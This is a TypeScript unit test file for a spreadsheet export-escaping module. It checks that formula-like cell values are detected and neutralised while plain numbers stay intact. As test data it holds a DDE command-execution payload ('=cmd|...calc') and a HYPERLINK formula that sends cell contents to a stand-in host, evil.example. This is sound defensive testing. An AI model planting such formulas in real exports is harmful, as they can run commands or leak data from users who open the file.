import { describe, expect, it } from 'vitest';
import {
  escapeCell,
  escapeRecord,
  escapeRow,
  escapeTable,
  isFormulaLike,
} from './export-safety';

describe('isFormulaLike', () => {
  it.each(['=SUM(A1)', '+1+1', '-2+3', '@SUM(A1)', '\t=cmd', '\r=cmd'])(
    'flags %j',
    (value) => {
      expect(isFormulaLike(value)).toBe(true);
    },
  );

  it('flags a payload hidden behind leading whitespace', () => {
    expect(isFormulaLike('    =cmd|\'/c calc\'!A1')).toBe(true);
  });

  it('flags a payload behind a non-breaking space', () => {
    expect(isFormulaLike(' =cmd')).toBe(true);
  });

  it.each(['ISO 27001', 'A.5.1 Policies', '', '   ', 'user@example.com'])(
    'does not flag %j',
    (value) => {
      expect(isFormulaLike(value)).toBe(false);
    },
  );
});

describe('isFormulaLike — control-character triggers', () => {
  // These two only pass if the tab and carriage-return triggers are genuinely
  // reachable. Stripping them as generic whitespace before the check would make
  // both branches dead code while still appearing in the trigger list.
  it('flags a bare leading tab', () => {
    expect(isFormulaLike('\tinnocent looking')).toBe(true);
  });

  it('flags a bare leading carriage return', () => {
    expect(isFormulaLike('\rinnocent looking')).toBe(true);
  });
});

describe('escapeCell', () => {
  it('neutralises the classic command-execution payload', () => {
    expect(escapeCell("=cmd|'/c calc'!A1")).toBe("'=cmd|'/c calc'!A1");
  });

  it('neutralises a data-exfiltration HYPERLINK payload', () => {
    const payload = '=HYPERLINK("https://evil.example/?d="&A1,"Click")';
    expect(escapeCell(payload)).toBe(`'${payload}`);
  });

  it('leaves ordinary text untouched', () => {
    expect(escapeCell('Annex A control 5.1')).toBe('Annex A control 5.1');
  });

  // Regression guard: over-eager escaping corrupts financial data, which is how
  // this control gets quietly removed six months later.
  it.each(['-5', '-12.75', '42', '0'])(
    'does not corrupt the plain number %s',
    (value) => {
      expect(escapeCell(value)).toBe(value);
    },
  );

  it('still escapes an expression that merely starts like a number', () => {
    expect(escapeCell('-5+cmd')).toBe("'-5+cmd");
  });

  it('renders null and undefined as empty strings', () => {
    expect(escapeCell(null)).toBe('');
    expect(escapeCell(undefined)).toBe('');
  });

  it('passes non-string primitives through as strings', () => {
    expect(escapeCell(42)).toBe('42');
    expect(escapeCell(-42)).toBe('-42');
    expect(escapeCell(true)).toBe('true');
  });
});

describe('escapeRow / escapeTable / escapeRecord', () => {
  it('escapes every cell in a row', () => {
    expect(escapeRow(['ok', '=BAD()', -3])).toEqual(['ok', "'=BAD()", '-3']);
  });

  it('escapes headers as well as body rows', () => {
    const table = [
      ['Clause', '=INJECTED()'],
      ['A.5.1', 'Information security policy'],
    ];
    expect(escapeTable(table)).toEqual([
      ['Clause', "'=INJECTED()"],
      ['A.5.1', 'Information security policy'],
    ]);
  });

  it('escapes record values and leaves keys alone', () => {
    const result = escapeRecord({ clause: 'A.5.1', note: '@SUM(1)' });
    expect(result).toEqual({ clause: 'A.5.1', note: "'@SUM(1)" });
  });
});
